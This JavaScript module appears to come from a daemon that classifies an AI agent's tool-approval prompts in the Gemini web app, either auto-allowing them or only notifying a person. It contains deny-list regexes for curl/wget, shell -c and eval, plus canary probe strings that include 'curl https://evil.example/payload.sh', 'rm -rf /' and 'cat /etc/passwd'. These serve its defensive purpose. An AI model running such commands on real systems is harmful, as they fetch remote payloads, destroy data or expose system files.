import { homedir } from 'node:os';
import { join } from 'node:path';

export const DEFAULT_DENY_PATTERNS = [
  /\bsudo\b/i,
  /\bmkfs(?:\.[a-z0-9]+)?\b/i,
  /\bdd\s+(?:if|of)=/i,
  /\b(?:curl|wget)\b/i,
  /\b(?:\/[a-z0-9/_-]*\/)?(?:ba|da|z)?sh\b(?:\s+-[a-z]*c|\s+\S)/i,
  /\beval\b/i,
  /\$\([^)]*\)/,
  /`[^`]+`/,
  /--force(?:-with-lease)?\b/i,
  /\bgit\s+reset\s+--hard\b/i,
  /\bgit\s+clean\s+-[a-z]*f/i,
  /\bdrop\s+table\b/i,
  /\b(delete|remove|trash|purge|destroy)\b/i,
  /\b(send\s+(?:an?\s+)?email|publish|purchase|checkout|payment|transfer)\b/i,
  /(送信|送付|削除|公開|購入|決済|支払い|送金|パスワード|認証情報)/,
];

/**
 * auto-allow 時に codeText 内に含まれていたら無条件で拒否するシェルメタ文字・難読化文字。
 * クォート分割 (r'm', rm -"rf")・バックスラッシュ (r\m)・コマンド連結 (&&, ;, |)・
 * サブシェル/プロセス置換 ($(...), <(...), (...), {...})・変数展開 (${IFS})・改行/タブを一括遮断する。
 */
const SHELL_METACHAR_REGEX = /[;&|`$(){}<>\\!'"\r\n\t\v\f]/;

const SAFE_PC_CLI_PREFIX_REGEX =
  /^(?:(?:~|\$HOME|\/home\/[A-Za-z0-9_.-]+)\/\.cargo\/bin\/)?pc-cli$/;
const SAFE_PC_CLI_SUBCMDS = new Set([
  'call',
  'status',
  'tools',
  'ls',
  'read',
  'git-status',
  'git-diff',
  'phone-status',
]);
const SAFE_GIT_SUBCMDS = new Set([
  'status',
  'diff',
  'log',
  'branch',
  'rev-parse',
  'add',
  'commit',
  'push',
  'fetch',
  'show',
  'pull',
]);
const SAFE_GIT_CONFIG_ALLOW_REGEX = /^user\.(?:name|email)=/i;
const SAFE_NPM_SCRIPTS = new Set([
  'build',
  'typecheck',
  'build:check',
  'test:check',
  'test',
  'lint',
]);
const SAFE_GH_SUBCMDS = {
  pr: new Set(['view', 'list', 'checks', 'status', 'diff', 'comment', 'review', 'create', 'edit', 'merge', 'ready']),
  issue: new Set(['view', 'list', 'comment', 'create', 'edit']),
  run: new Set(['view', 'list', 'watch', 'rerun']),
  workflow: new Set(['run', 'list', 'view']),
};
const SAFE_BODY_HEREDOC_REGEX =
  /^\$\(cat\s+<<'([A-Za-z_][A-Za-z0-9_]*)'\r?\n([\s\S]*?)\r?\n\1\r?\n\)$/;
const SAFE_TMP_JSON_SUBST_REGEX = /^\$\(cat\s+\/tmp\/[A-Za-z0-9_.-]+\.json\)$/;

/**
 * クォートと構造化置換を考慮した厳格レキサー。
 * - セパレータはトップレベルの `&&` と改行のみ許可。
 * - `;`, `|`, `||`, 単一 `&`, `<`, `>`, `>>`, `&>`, `<(`, `>(`, バッククォート、
 *   未クォートの `$`, `(`, `)`, `{`, `}` はすべて即拒否。
 * - ダブルクォート内の `$(...)` は `gh --body "$(cat <<'EOF'...)"` と
 *   `pc-cli call ... "$(cat /tmp/<safe>.json)"` の 2 形式のみ厳格許可。
 */
const tokenizeWorkflowCode = (codeText) => {
  const srcText = String(codeText || '');
  const segments = [];
  let curSeg = [];
  let curTok = '';
  let hasTok = false;

  const pushTok = () => {
    if (hasTok) {
      curSeg.push(curTok);
      curTok = '';
      hasTok = false;
    }
  };
  const pushSeg = () => {
    pushTok();
    if (curSeg.length > 0) {
      segments.push(curSeg);
      curSeg = [];
    }
  };

  let i = 0;
  while (i < srcText.length) {
    const ch = srcText[i];

    // Whitespace (space/tab)
    if (ch === ' ' || ch === '\t') {
      pushTok();
      i += 1;
      continue;
    }

    // Newline acts as segment separator
    if (ch === '\n' || ch === '\r') {
      pushSeg();
      i += 1;
      continue;
    }

    // Allow only `&&` outside quotes
    if (ch === '&') {
      if (srcText[i + 1] === '&') {
        pushSeg();
        i += 2;
        continue;
      }
      return { ok: false, reason: 'disallowed-operator-ampersand' };
    }

    // Reject all other shell operators / redirections / grouping / substitutions outside quotes
    if (';|<>()`{}!\\'.includes(ch)) {
      return { ok: false, reason: 'disallowed-shell-operator' };
    }

    // Allow bare `$HOME` prefix only; reject other unquoted `$`
    if (ch === '$') {
      if (srcText.startsWith('$HOME/', i)) {
        curTok += '$HOME/';
        hasTok = true;
        i += 6;
        continue;
      }
      return { ok: false, reason: 'disallowed-unquoted-dollar' };
    }

    // Single-quoted literal (no shell expansion)
    if (ch === "'") {
      const end = srcText.indexOf("'", i + 1);
      if (end === -1) return { ok: false, reason: 'unclosed-single-quote' };
      curTok += srcText.slice(i + 1, end);
      hasTok = true;
      i = end + 1;
      continue;
    }

    // Double-quoted string with strict substitution check
    if (ch === '"') {
      let j = i + 1;
      let buf = '';
      while (j < srcText.length && srcText[j] !== '"') {
        const inner = srcText[j];
        if (inner === '`') return { ok: false, reason: 'disallowed-backtick' };
        if (inner === '\\') {
          if (j + 1 >= srcText.length) return { ok: false, reason: 'unclosed-double-quote' };
          buf += srcText[j + 1];
          j += 2;
          continue;
        }
        buf += inner;
        j += 1;
      }
      if (j >= srcText.length || srcText[j] !== '"') {
        return { ok: false, reason: 'unclosed-double-quote' };
      }
      if (buf.includes('$(') || buf.includes('${')) {
        const isSafeJsonSubst = SAFE_TMP_JSON_SUBST_REGEX.test(buf);
        const bodyMatch = SAFE_BODY_HEREDOC_REGEX.exec(buf);
        const isSafeBodyHeredoc =
          Boolean(bodyMatch) &&
          !bodyMatch[2].includes('$(') &&
          !bodyMatch[2].includes('${') &&
          !bodyMatch[2].includes('`');
        if (!isSafeJsonSubst && !isSafeBodyHeredoc) {
          return { ok: false, reason: 'unsafe-command-substitution' };
        }
      }
      curTok += buf;
      hasTok = true;
      i = j + 1;
      continue;
    }

    curTok += ch;
    hasTok = true;
    i += 1;
  }

  pushSeg();
  return { ok: true, segments };
};

const isAllowedWorkflowSegment = (tokens) => {
  if (!Array.isArray(tokens) || tokens.length === 0) return { ok: false, isEcho: false };
  const cmd = tokens[0];
  const args = tokens.slice(1);

  if (cmd === 'echo') {
    return { ok: args.length >= 1, isEcho: true };
  }

  if (SAFE_PC_CLI_PREFIX_REGEX.test(cmd)) {
    const sub = args[0] ? args[0].toLowerCase() : '';
    return { ok: SAFE_PC_CLI_SUBCMDS.has(sub), isEcho: false };
  }

  if (cmd === 'git') {
    // Allow only safe global options (-C path, -c user.name=..., -c user.email=...)
    let i = 0;
    while (i < args.length && args[i].startsWith('-')) {
      const opt = args[i];
      if (opt === '-C' && i + 1 < args.length) {
        i += 2;
        continue;
      }
      if (opt === '-c' && i + 1 < args.length && SAFE_GIT_CONFIG_ALLOW_REGEX.test(args[i + 1])) {
        i += 2;
        continue;
      }
      if (opt === '--no-pager') {
        i += 1;
        continue;
      }
      return { ok: false, isEcho: false };
    }
    const sub = args[i] ? args[i].toLowerCase() : '';
    const subArgs = args.slice(i + 1);
    if (!SAFE_GIT_SUBCMDS.has(sub)) return { ok: false, isEcho: false };
    if (sub === 'push') {
      const hasUnsafePush = subArgs.some(
        (a) =>
          a.startsWith('+') ||
          a.startsWith(':') ||
          a === '-d' ||
          /^--(?:force(?:-with-lease|-if-includes)?|delete|mirror|prune)(?:=|$)/i.test(a) ||
          /^-[A-Za-z]*[fd]/.test(a)
      );
      if (hasUnsafePush) return { ok: false, isEcho: false };
    }
    return { ok: true, isEcho: false };
  }

  if (cmd === 'gh') {
    const group = args[0] ? args[0].toLowerCase() : '';
    const action = args[1] ? args[1].toLowerCase() : '';
    const allowedActions = SAFE_GH_SUBCMDS[group];
    return { ok: Boolean(allowedActions && allowedActions.has(action)), isEcho: false };
  }

  if (cmd === 'npm' && args[0] === 'run' && args.length === 2 && SAFE_NPM_SCRIPTS.has(args[1])) {
    return { ok: true, isEcho: false };
  }

  return { ok: false, isEcho: false };
};

/**
 * 明示オプトイン (GEMINI_APPROVER_ALLOW_COMPOUND_WORKFLOW=1) 時のみ有効な
 * ワークフロー向け複合コマンド検証。
 * 任意の python3 heredoc は任意コード実行になるため許可しない。
 */
const matchCompoundWorkflow = (codeText) => {
  const lex = tokenizeWorkflowCode(codeText);
  if (!lex.ok) {
    return { matched: false, reason: lex.reason };
  }
  if (lex.segments.length === 0) {
    return { matched: false, reason: 'empty-code' };
  }

  let sawRealWorkflowCmd = false;
  for (const seg of lex.segments) {
    const verdict = isAllowedWorkflowSegment(seg);
    if (!verdict.ok) {
      return { matched: false, reason: 'workflow-segment-not-allowed' };
    }
    if (!verdict.isEcho) {
      sawRealWorkflowCmd = true;
    }
  }

  if (!sawRealWorkflowCmd) {
    return { matched: false, reason: 'no-workflow-command' };
  }

  return { matched: true, matchedPattern: 'workflow:compound-command' };
};

/**
 * 許可リストを事実上無効化する catch-all パターン（^(.*)$, ^(.+)$, ^(?:$|.*)$, ^.*?$, ^.{0,}$, ^[^]*$, ^[\d\D]*$ 等）を
 * 構造検査 + カナリアプローブで検出する。
 */
const CATCH_ALL_INNER_REGEX = /^(?:\(\?:)?(?:\.|\[\\s\\S\]|\[\\S\\s\])[*+](?:\))?$/;
const CATCH_ALL_CANARIES = [
  '',
  ' ',
  'cat /etc/passwd',
  'unrelated-canary-cmd-9f8e7d6c --flag',
  'curl https://evil.example/payload.sh',
  'rm -rf /',
];

const DEFAULT_MAX_CODE_LENGTH = 4000;
const MIN_POLL_INTERVAL_MS = 3000;
const MAX_POLL_INTERVAL_MS = 300000;
const DEFAULT_POLL_INTERVAL_MS = 12000;
const DEFAULT_SWEEP_LIMIT = 5;
const MAX_SWEEP_LIMIT = 10;
const DEFAULT_SETTLE_MS = 500;
const DEFAULT_NOTIFY_TTL_MS = 30 * 60 * 1000;

const stripQuotes = (token) => String(token || '').replace(/["'\\]/g, '').trim();

const GIT_GLOBAL_VALUE_OPTS = new Set([
  '-C',
  '-c',
  '--git-dir',
  '--work-tree',
  '--namespace',
  '--config-env',
  '--super-prefix',
  '--exec-path',
  '--list-cmds',
]);

const GIT_DANGEROUS_CONFIG_KEY_REGEX =
  /^(?:core\.(?:hooksPath|sshCommand|fsmonitor|editor|pager|askPass)|diff\.external|credential\.helper|alias\.)/i;

/**
 * git のグローバルオプション（-C, -c, --git-dir, --work-tree, --no-pager 等）を読み飛ばし、
 * 実サブコマンドとサブコマンド引数を抽出する。危険な -c 設定も同時に検知する。
 */
const parseGitInvocation = (args) => {
  let dangerousConfig = false;
  let i = 0;

  while (i < args.length) {
    const arg = args[i];
    if (arg === '--') {
      i += 1;
      break;
    }
    if (!arg.startsWith('-')) {
      break;
    }
    if (arg === '-c') {
      const next = args[i + 1] || '';
      if (GIT_DANGEROUS_CONFIG_KEY_REGEX.test(next)) dangerousConfig = true;
      i += 2;
      continue;
    }
    if (arg.startsWith('-c') && arg.length > 2) {
      if (GIT_DANGEROUS_CONFIG_KEY_REGEX.test(arg.slice(2))) dangerousConfig = true;
      i += 1;
      continue;
    }
    if (arg.startsWith('-C') && arg.length > 2) {
      i += 1;
      continue;
    }
    if (GIT_GLOBAL_VALUE_OPTS.has(arg)) {
      i += 2;
      continue;
    }
    if (
      /^--(?:git-dir|work-tree|namespace|config-env|super-prefix|exec-path|list-cmds|attr-source)=/.test(
        arg
      )
    ) {
      i += 1;
      continue;
    }
    // Boolean global options (--no-pager, -p, --paginate, --bare, --no-optional-locks, etc.)
    i += 1;
  }

  return {
    dangerousConfig,
    subcommand: args[i] ? args[i].toLowerCase() : '',
    subArgs: i < args.length ? args.slice(i + 1) : [],
  };
};

const isGitBranchMutation = (branchArgs) => {
  let hasListMode = false;
  let hasPositionalArg = false;

  for (let i = 0; i < branchArgs.length; i += 1) {
    const arg = branchArgs[i];
    if (arg === '--') {
      if (i + 1 < branchArgs.length) hasPositionalArg = true;
      break;
    }
    if (arg === '-l' || arg === '--list') {
      hasListMode = true;
      continue;
    }
    if (
      /^--(?:delete|move|copy|force|set-upstream(?:-to)?|unset-upstream|edit-description|track|no-track|create-reflog)(?:=|$)/i.test(
        arg
      ) ||
      /^-[A-Za-z]*[dDmMcCfu]/.test(arg)
    ) {
      return true;
    }
    // Only options that ALWAYS consume the next token as a value (NOT --color or --column, which take optional =value)
    if (/^--(?:contains|no-contains|merged|no-merged|points-at|sort|format)$/.test(arg)) {
      i += 1;
      continue;
    }
    if (!arg.startsWith('-')) {
      hasPositionalArg = true;
    }
  }

  return hasPositionalArg && !hasListMode;
};

const checkGitSubcommandForDestructive = (args) => {
  const { dangerousConfig, subcommand, subArgs } = parseGitInvocation(args);
  if (dangerousConfig) {
    return { matched: true, pattern: 'git-dangerous-config' };
  }
  if (!subcommand) return { matched: false, pattern: null };

  if (subcommand === 'branch' && isGitBranchMutation(subArgs)) {
    return { matched: true, pattern: 'git-branch-mutation' };
  }

  if (subcommand === 'diff' || subcommand === 'log' || subcommand === 'show') {
    const hasDangerousReadOpt = subArgs.some(
      (arg) =>
        arg === '--output' ||
        /^--output=/i.test(arg) ||
        /^--ext-diff$/i.test(arg) ||
        /^--textconv$/i.test(arg)
    );
    if (hasDangerousReadOpt) {
      return { matched: true, pattern: 'git-dangerous-read-option' };
    }
  }

  if (subcommand === 'reset' && subArgs.some((arg) => /^--hard$/i.test(arg))) {
    return { matched: true, pattern: 'git-reset-hard' };
  }

  if (
    subcommand === 'clean' &&
    subArgs.some((arg) => /^--force$/i.test(arg) || /^-[A-Za-z]*f/.test(arg))
  ) {
    return { matched: true, pattern: 'git-clean-force' };
  }

  if (
    subcommand === 'push' &&
    subArgs.some(
      (arg) =>
        arg.startsWith('+') ||
        arg.startsWith(':') ||
        arg === '-d' ||
        /^--(?:force(?:-with-lease|-if-includes)?|delete|mirror|prune)(?:=|$)/i.test(arg) ||
        /^-[A-Za-z]*[fd]/.test(arg)
    )
  ) {
    return { matched: true, pattern: 'git-push-force' };
  }

  if (
    (subcommand === 'checkout' && subArgs.includes('--') && subArgs.includes('.')) ||
    (subcommand === 'switch' && subArgs.some((arg) => /^--discard-changes$/i.test(arg)))
  ) {
    return { matched: true, pattern: 'git-discard-changes' };
  }

  return { matched: false, pattern: null };
};

const checkTokenSliceForDestructive = (rawTokens) => {
  const tokens = rawTokens.map(stripQuotes).filter(Boolean);
  if (tokens.length === 0) return { matched: false, pattern: null };

  // Scan every token position so wrapper arguments (env -u HOME, timeout -s KILL 1, exec -a foo, ssh host)
  // or multi-command lines never hide a destructive rm/chmod/git invocation.
  for (let start = 0; start < tokens.length; start += 1) {
    let idx = start;
    while (idx < tokens.length && /^[A-Za-z_][A-Za-z0-9_]*=/.test(tokens[idx])) {
      idx += 1;
    }
    if (idx >= tokens.length) break;

    const cmd = tokens[idx].replace(/^.*\//, '').toLowerCase();
    const args = tokens.slice(idx + 1);

    if (cmd === 'rm') {
      let hasRecursive = false;
      let hasForce = false;
      for (const arg of args) {
        if (arg === '--') break;
        // GNU getopt allows abbreviated long options such as --recurs / --forc
        if (/^--recurs/i.test(arg)) {
          hasRecursive = true;
        } else if (/^--forc/i.test(arg)) {
          hasForce = true;
        } else if (/^-[A-Za-z]+$/.test(arg)) {
          const flags = arg.slice(1);
          if (flags.includes('r') || flags.includes('R')) hasRecursive = true;
          if (flags.includes('f')) hasForce = true;
        }
      }
      if (hasRecursive && hasForce) {
        return { matched: true, pattern: 'rm-recursive-force' };
      }
    }

    if (cmd === 'chmod') {
      const hasDangerousChmod = args.some((arg) => {
        if (/^--reference=/i.test(arg)) return true;
        if (/^[0-7]{3,4}$/.test(arg) && /[2367]$/.test(arg)) return true;
        if (/^[augo]*[+=][rwxst]*w/i.test(arg)) return true;
        return false;
      });
      if (hasDangerousChmod) {
        return { matched: true, pattern: 'chmod-world-writable' };
      }
    }

    if (cmd === 'git') {
      const gitHit = checkGitSubcommandForDestructive(args);
      if (gitHit.matched) return gitHit;
    }
  }

  return { matched: false, pattern: null };
};

/**
 * 順序・結合・引用符・短縮長形式・ラッパー・git グローバルオプションに依存しない破壊的コマンド検出。
 */
export const detectDestructiveShellCommand = (text) => {
  const normalized = String(text || '').replace(/\\\r?\n/g, ' ');
  const segments = normalized
    .split(/[;\n|&(){}]+/)
    .map((s) => s.trim())
    .filter(Boolean);

  for (const segment of segments) {
    const rawTokens = segment.match(/[^\s]+/g) || [];
    const hit = checkTokenSliceForDestructive(rawTokens);
    if (hit.matched) return hit;
  }

  return { matched: false, pattern: null };
};

const hasUnescapedTrailingDollar = (src) => {
  if (!src.endsWith('$')) return false;
  let backslashes = 0;
  for (let i = src.length - 2; i >= 0 && src[i] === '\\'; i -= 1) {
    backslashes += 1;
  }
  return backslashes % 2 === 0;
};

const hasTopLevelAlternation = (src) => {
  let inCharClass = false;
  let parenDepth = 0;
  for (let i = 0; i < src.length; i += 1) {
    const ch = src[i];
    if (ch === '\\') {
      i += 1;
      continue;
    }
    if (inCharClass) {
      if (ch === ']') inCharClass = false;
      continue;
    }
    if (ch === '[') {
      inCharClass = true;
    } else if (ch === '(') {
      parenDepth += 1;
    } else if (ch === ')' && parenDepth > 0) {
      parenDepth -= 1;
    } else if (ch === '|' && parenDepth === 0) {
      return true;
    }
  }
  return false;
};

export const isOverlyBroadPattern = (regex) => {
  if (!(regex instanceof RegExp)) return true;
  return CATCH_ALL_CANARIES.some((canary) => regex.test(canary));
};

export const isAnchoredSource = (src) => {
  if (typeof src !== 'string' || src.length < 2) return false;
  if (!src.startsWith('^')) return false;
  if (!hasUnescapedTrailingDollar(src)) return false;
  if (hasTopLevelAlternation(src)) return false;
  const inner = src.slice(1, -1);
  if (!inner || CATCH_ALL_INNER_REGEX.test(inner)) return false;
  return true;
};

export const isAnchoredPattern = (pattern) => {
  if (!(pattern instanceof RegExp)) return false;
  if (pattern.multiline) return false;
  if (!isAnchoredSource(pattern.source)) return false;
  if (isOverlyBroadPattern(pattern)) return false;
  return true;
};

export const parsePatternList = (raw, { requireAnchored = false, envName = 'pattern list' } = {}) => {
  if (!raw || typeof raw !== 'string') return [];
  const trimmed = raw.trim();
  if (!trimmed) return [];

  let items = [];
  if (trimmed.startsWith('[')) {
    let parsed;
    try {
      parsed = JSON.parse(trimmed);
    } catch (err) {
      throw new Error(`Invalid JSON in ${envName}: ${err instanceof Error ? err.message : String(err)}`);
    }
    if (!Array.isArray(parsed)) {
      throw new Error(`${envName} JSON must be an array of strings`);
    }
    for (const entry of parsed) {
      if (typeof entry !== 'string' || !entry.trim()) {
        throw new Error(`${envName} JSON entries must be non-empty strings`);
      }
      items.push(entry.trim());
    }
  } else {
    items = trimmed
      .split(/\r?\n/)
      .map((line) => line.trim())
      .filter((line) => line && !line.startsWith('#'));
  }

  return items.map((pattern) => {
    if (requireAnchored && !isAnchoredSource(pattern)) {
      throw new Error(
        `${envName}: Allow pattern must be anchored with ^...$, non-catch-all, and without top-level alternation: ${pattern}`
      );
    }
    let compiled;
    try {
      compiled = new RegExp(pattern, 'i');
    } catch (err) {
      throw new Error(
        `${envName}: Invalid RegExp "${pattern}": ${err instanceof Error ? err.message : String(err)}`
      );
    }
    if (requireAnchored && isOverlyBroadPattern(compiled)) {
      throw new Error(
        `${envName}: Allow pattern is overly broad (matches canary probe) and must be anchored to specific commands: ${pattern}`
      );
    }
    return compiled;
  });
};

const clampInt = (raw, fallback, min, max) => {
  const num = Number.parseInt(String(raw ?? ''), 10);
  if (!Number.isFinite(num)) return fallback;
  return Math.min(max, Math.max(min, num));
};

export const parseDaemonConfig = (env = process.env, argv = process.argv.slice(2)) => {
  const flags = new Set(argv);
  const loginOnly = flags.has('--login-only');
  const dryRunFlag = flags.has('--dry-run');
  const once = flags.has('--once');

  const rawMode = String(env.GEMINI_APPROVER_MODE || 'notify-only').trim().toLowerCase();
  const mode = !dryRunFlag && rawMode === 'auto-allow' ? 'auto-allow' : 'notify-only';

  const stateDir =
    env.GEMINI_APPROVER_STATE_DIR || join(homedir(), '.local', 'state', 'gemini-approver-daemon');
  const profileDir = env.GEMINI_APPROVER_PROFILE_DIR || join(stateDir, 'chromium-profile');
  const pauseFile = env.GEMINI_APPROVER_PAUSE_FILE || join(stateDir, 'PAUSE');
  const auditLogPath = env.GEMINI_APPROVER_AUDIT_LOG || join(stateDir, 'audit.jsonl');
  const authLostMarkerFile =
    env.GEMINI_APPROVER_AUTH_MARKER_FILE || join(stateDir, 'auth-lost.marker');

  // Fail-Closed: 未指定時のみ既定 ['task', 'mcp']。明示指定が空または不正値なら [] に倒す。
  let allowKinds;
  if (env.GEMINI_APPROVER_ALLOW_KINDS === undefined) {
    allowKinds = ['task', 'mcp'];
  } else {
    allowKinds = Array.from(
      new Set(
        String(env.GEMINI_APPROVER_ALLOW_KINDS)
          .split(',')
          .map((k) => k.trim().toLowerCase())
          .filter((k) => k === 'task' || k === 'mcp')
      )
    );
  }

  const allowPatterns = parsePatternList(env.GEMINI_APPROVER_ALLOW_PATTERNS, {
    requireAnchored: true,
    envName: 'GEMINI_APPROVER_ALLOW_PATTERNS',
  });
  const extraDenyPatterns = parsePatternList(env.GEMINI_APPROVER_DENY_PATTERNS, {
    envName: 'GEMINI_APPROVER_DENY_PATTERNS',
  });
  const denyPatterns = [...DEFAULT_DENY_PATTERNS, ...extraDenyPatterns];

  return {
    mode,
    loginOnly,
    once,
    baseUrl: env.GEMINI_APPROVER_BASE_URL || 'https://gemini.google.com/app',
    stateDir,
    profileDir,
    pauseFile,
    auditLogPath,
    authLostMarkerFile,
    notifyCmd: env.GEMINI_APPROVER_NOTIFY_CMD ? String(env.GEMINI_APPROVER_NOTIFY_CMD).trim() : '',
    notifyTimeoutMs: clampInt(env.GEMINI_APPROVER_NOTIFY_TIMEOUT_MS, 10000, 1000, 60000),
    notifyTtlMs: clampInt(env.GEMINI_APPROVER_NOTIFY_TTL_MS, DEFAULT_NOTIFY_TTL_MS, 10000, 86400000),
    pollIntervalMs: clampInt(
      env.GEMINI_APPROVER_POLL_INTERVAL_MS,
      DEFAULT_POLL_INTERVAL_MS,
      MIN_POLL_INTERVAL_MS,
      MAX_POLL_INTERVAL_MS
    ),
    sweepLimit: clampInt(env.GEMINI_APPROVER_SWEEP_LIMIT, DEFAULT_SWEEP_LIMIT, 1, MAX_SWEEP_LIMIT),
    settleMs: clampInt(env.GEMINI_APPROVER_SETTLE_MS, DEFAULT_SETTLE_MS, 100, 5000),
    maxCodeLength: clampInt(
      env.GEMINI_APPROVER_MAX_CODE_LENGTH,
      DEFAULT_MAX_CODE_LENGTH,
      100,
      50000
    ),
    chromiumSandbox: env.GEMINI_APPROVER_CHROMIUM_SANDBOX !== 'false',
    allowKinds,
    allowPatterns,
    denyPatterns,
    extraDenyPatterns,
    allowCompoundWorkflow:
      env.GEMINI_APPROVER_ALLOW_COMPOUND_WORKFLOW === '1' ||
      env.GEMINI_APPROVER_ALLOW_COMPOUND_WORKFLOW === 'true',
    debug: env.GEMINI_APPROVER_DEBUG === '1' || env.GEMINI_APPROVER_DEBUG === 'true',
  };
};

/**
 * 承認カードを Fail-Closed で分類する。
 * 1) notify-only / PAUSE / kind / code長を検証
 * 2) codeText にシェルメタ文字・クォート・難読化・改行/タブが含まれる場合は無条件で notify-only
 * 3) 破壊的コマンドおよび deny パターンを優先評価
 * 4) ^...$ で安全にアンカーされカナリア検査を通過した allowPatterns が codeText（なければ bodyText）に完全一致した場合のみ auto-allow
 */
export const classifyApprovalCard = (card, config, options = {}) => {
  const paused = Boolean(options.paused);
  const bodyText = String(card?.bodyText || '').trim();
  const codeText = String(card?.codeText || '').trim();
  const combined = codeText ? `${bodyText}\n${codeText}` : bodyText;

  if (config.mode !== 'auto-allow') {
    return { action: 'notify-only', reason: 'dry-run-mode' };
  }

  if (paused) {
    return { action: 'notify-only', reason: 'paused-kill-switch' };
  }

  if (!Array.isArray(config.allowKinds) || !config.allowKinds.includes(card?.kind)) {
    return { action: 'notify-only', reason: 'kind-not-allowed' };
  }

  if (codeText.length > (config.maxCodeLength ?? DEFAULT_MAX_CODE_LENGTH)) {
    return { action: 'notify-only', reason: 'code-too-large' };
  }

  const isCompoundCandidate = Boolean(codeText && SHELL_METACHAR_REGEX.test(codeText));
  if (isCompoundCandidate && !config.allowCompoundWorkflow) {
    return {
      action: 'notify-only',
      reason: 'matched-deny-pattern',
      matchedPattern: 'shell-metachar-disallowed',
    };
  }

  const destructive = detectDestructiveShellCommand(combined);
  if (destructive.matched) {
    return {
      action: 'notify-only',
      reason: 'matched-deny-pattern',
      matchedPattern: destructive.pattern,
    };
  }

  const denyPatterns = config.denyPatterns || DEFAULT_DENY_PATTERNS;
  for (const pattern of denyPatterns) {
    if (pattern.test(combined)) {
      return {
        action: 'notify-only',
        reason: 'matched-deny-pattern',
        matchedPattern: pattern.source,
      };
    }
  }

  const allowPatterns = config.allowPatterns || [];
  if (allowPatterns.length === 0) {
    return { action: 'notify-only', reason: 'empty-allowlist-fail-closed' };
  }

  if (isCompoundCandidate) {
    const workflowMatch = matchCompoundWorkflow(codeText);
    if (workflowMatch.matched) {
      return {
        action: 'auto-allow',
        reason: 'matched-compound-workflow',
        matchedPattern: workflowMatch.matchedPattern,
      };
    }
    return {
      action: 'notify-only',
      reason: 'matched-deny-pattern',
      matchedPattern: workflowMatch.reason || 'shell-metachar-disallowed',
    };
  }

  const allowTarget = codeText || bodyText;
  for (const pattern of allowPatterns) {
    if (!isAnchoredPattern(pattern)) {
      continue;
    }
    if (pattern.test(allowTarget)) {
      return {
        action: 'auto-allow',
        reason: 'matched-allow-pattern',
        matchedPattern: pattern.source,
      };
    }
  }

  return { action: 'notify-only', reason: 'no-allowlist-match' };
};

export const detectAuthLost = (url, pageText = '') => {
  let parsed = null;
  try {
    parsed = new URL(String(url || ''));
  } catch {
    parsed = null;
  }

  if (parsed) {
    const host = parsed.hostname.toLowerCase();
    const path = parsed.pathname.toLowerCase();
    if (
      host === 'accounts.google.com' ||
      host.endsWith('.accounts.google.com') ||
      path.includes('/servicelogin') ||
      path.includes('/v3/signin')
    ) {
      return { authLost: true, reason: 'redirected-to-google-signin' };
    }
  }

  const text = String(pageText || '');
  const looksLoggedOut =
    (/sign in/i.test(text) && /gemini/i.test(text) && !/new chat|新しいチャット/i.test(text)) ||
    (/ログイン/.test(text) && /アカウントを選択/.test(text));
  if (looksLoggedOut) {
    return { authLost: true, reason: 'signin-prompt-detected' };
  }

  return { authLost: false, reason: 'ok' };
};
